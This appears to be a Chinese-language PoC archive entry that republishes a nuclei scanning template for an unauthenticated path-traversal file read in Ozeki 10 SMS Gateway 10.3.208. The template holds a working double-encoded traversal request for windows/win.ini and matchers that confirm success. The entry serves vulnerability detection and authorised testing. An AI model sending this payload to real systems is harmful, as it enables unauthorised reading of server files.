---
title: 'ozeki-10-sms-gateway: Ozeki 10 SMS Gateway 10.3.208 - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ozeki 10 SMS Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ozeki-10-sms-gateway.yaml
biupoc_url: https://poc.biu.life/ti/jZi9Q5C8tGLfnriZJEgXKatVzAwsDbrqfgc1ur18oMv1e3EkDzXNwrmfr7NFepd_RHM8Abylonxg85QzQ1S4bvGUop25VOvD9naX68QsghxYaTW9tUxUAbE
references:
- https://www.exploit-db.com/exploits/51646
- https://www.vulncheck.com/advisories/ozeki-sms-gateway-unauthenticated-arbitrary-file-read
- https://www.cvedetails.com/cve/CVE-2023-7327/
- https://www.allsafe.com.tr/webapps-ozeki-sms-gateway-10-3-208-arbitrary-file-read-unauthenticated/
- https://cve.imfht.com/detail/CVE-2023-7327?lang=en
---

# ozeki-10-sms-gateway: Ozeki 10 SMS Gateway 10.3.208 - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jZi9Q5C8tGLfnriZJEgXKatVzAwsDbrqfgc1ur18oMv1e3EkDzXNwrmfr7NFepd_RHM8Abylonxg85QzQ1S4bvGUop25VOvD9naX68QsghxYaTW9tUxUAbE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ozeki 10 SMS Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An arbitrary file read vulnerability, also known as a "path traversal" or "directory traversal" vulnerability, occurs when an attacker is able to access files on a system that they shouldn't have access to. This vulnerability arises from improper input validation or insufficient access controls in an application.

## PoC

```yaml
id: ozeki-10-sms-gateway

info:
  name: Ozeki 10 SMS Gateway 10.3.208 - Arbitrary File Read
  author: r3Y3r53
  severity: high
  description: |
    An arbitrary file read vulnerability, also known as a "path traversal" or "directory traversal" vulnerability, occurs when an attacker is able to access files on a system that they shouldn't have access to. This vulnerability arises from improper input validation or insufficient access controls in an application.
  reference:
    - https://www.exploit-db.com/exploits/51646
    - https://ozeki-sms-gateway.com/attachments/702/installwindows_1689352737_OzekiSMSGateway_10.3.208.zip
  metadata:
    verified: true
    max-request: 1
  tags: ozeki,lfi,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fwindows/win.ini"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/octet-stream") && contains(body, "Mail") && contains(body, "files")'
        condition: and
# digest: 4b0a00483046022100b4ca1d71fa0d99cb0c364110cb39c51878d81dc634b01a896cbab6847a8b6079022100ba5e83cb4841cea8c39e8c664eee6c70ee2edaa8b7e006db805f441b2d707fb0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ozeki-10-sms-gateway-ozeki-10-sms-gateway-10-3-208-arbitrary-file-read.yaml`](../../pocs/2025/2025_ozeki-10-sms-gateway-ozeki-10-sms-gateway-10-3-208-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ozeki-10-sms-gateway.yaml
- https://www.exploit-db.com/exploits/51646
- https://www.vulncheck.com/advisories/ozeki-sms-gateway-unauthenticated-arbitrary-file-read
- https://www.cvedetails.com/cve/CVE-2023-7327/
- https://www.allsafe.com.tr/webapps-ozeki-sms-gateway-10-3-208-arbitrary-file-read-unauthenticated/
- https://cve.imfht.com/detail/CVE-2023-7327?lang=en
